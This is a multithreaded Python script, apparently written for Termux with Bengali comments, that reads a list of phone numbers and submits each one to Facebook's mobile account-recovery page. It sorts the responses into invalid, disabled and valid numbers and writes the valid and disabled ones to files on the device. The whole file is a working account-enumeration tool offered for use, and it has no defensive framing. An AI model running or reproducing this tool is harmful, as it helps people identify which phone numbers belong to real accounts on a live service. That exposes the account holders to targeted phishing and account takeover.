import os
import sys
import time
import threading
import queue
import requests

# ==========================================
# [TARGET] Facebook Mobile Recovery
# ==========================================
URL = "https://m.facebook.com/login/identify/"

# কালার কোড
G = '\033[92m' # Green
R = '\033[91m' # Red
Y = '\033[93m' # Yellow
C = '\033[1;36m' # Cyan
W = '\033[0m'  # White

file_lock = threading.Lock()

def banner():
    os.system('clear')
    print(G + """
    ===================================================
       T E R M U X   M A S T E R   (v1.0)
       [+] Background Workers   [+] Auto Save
    ===================================================
    """ + W)

# এটি হলো আমাদের "Worker" বা কাউন্টার (ফোনের জন্য)
def request_worker(worker_id, number_queue):
    while not number_queue.empty():
        try:
            number = number_queue.get(timeout=2)
            
            # ব্যাকগ্রাউন্ড রিকোয়েস্ট (ব্রাউজার লাগবে না)
            session = requests.Session()
            headers = {
                'User-Agent': 'Mozilla/5.0 (Linux; Android 10; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.77 Mobile Safari/537.36'
            }
            
            # ১. পেজ লোড করে ডাটা নেওয়া
            req1 = session.get(URL, headers=headers)
            
            # ২. ফর্ম ডাটা সাজানো (ফেসবুকের নিয়ম অনুযায়ী)
            data = {
                'email': number,
                'did_submit': '1'
            }
            
            # ৩. পোস্ট রিকোয়েস্ট (সার্চ বাটনে চাপ দেওয়ার মতো)
            resp = session.post(URL, data=data, headers=headers)
            text = resp.text.lower()

            # --- ANALYSIS ---
            if "did not match" in text or "no search results" in text:
                print(R + f" [INVALID] -> {number}" + W)
            
            elif "disabled" in text or "temporarily blocked" in text:
                print(Y + f" [DISABLED] -> {number}" + W)
                with file_lock:
                    with open("/sdcard/disabled.txt", "a") as f:
                        f.write(number + "\n")
            
            else:
                # ভ্যালিড (Valid)
                print(G + f" [VALID] Found -> {number}" + W)
                with file_lock:
                    with open("/sdcard/valid_numbers.txt", "a") as f:
                        f.write(number + "\n")

        except Exception:
            print(Y + f" [SKIP] Network -> {number}" + W)
        
        finally:
            number_queue.task_done()

def start_process():
    print(C + "\n [?] Input File Path (e.g /sdcard/list.txt): " + W)
    file_path = input(" Path -> ").strip()

    number_queue = queue.Queue()
    try:
        with open(file_path, 'r') as f:
            for line in f:
                if len(line.strip()) > 5:
                    number_queue.put(line.strip())
        print(G + f" [OK] Loaded {number_queue.qsize()} numbers." + W)
    except:
        print(R + " [!] File Not Found!" + W); return

    print(C + "\n [?] Speed/Threads (Rec: 10-20): " + W)
    try:
        worker_count = int(input(" Count -> ").strip())
    except:
        worker_count = 10

    print(G + f"\n [START] Running {worker_count} Workers..." + W)
    print("-" * 40)

    threads = []
    for i in range(worker_count):
        t = threading.Thread(target=request_worker, args=(i+1, number_queue))
        t.start()
        threads.append(t)
        time.sleep(0.1)

    for t in threads:
        t.join()

    print("-" * 40)
    print(G + " [DONE] Process Completed." + W)

def main():
    while True:
        banner()
        print(" [1] Start Check")
        print(" [2] Exit")
        
        choice = input("\n Enter Choice -> ").strip()

        if choice == '1':
            start_process()
            input(G + "\n [!] Press Enter to Menu..." + W)
        elif choice == '2':
            sys.exit()

if __name__ == "__main__":
    main()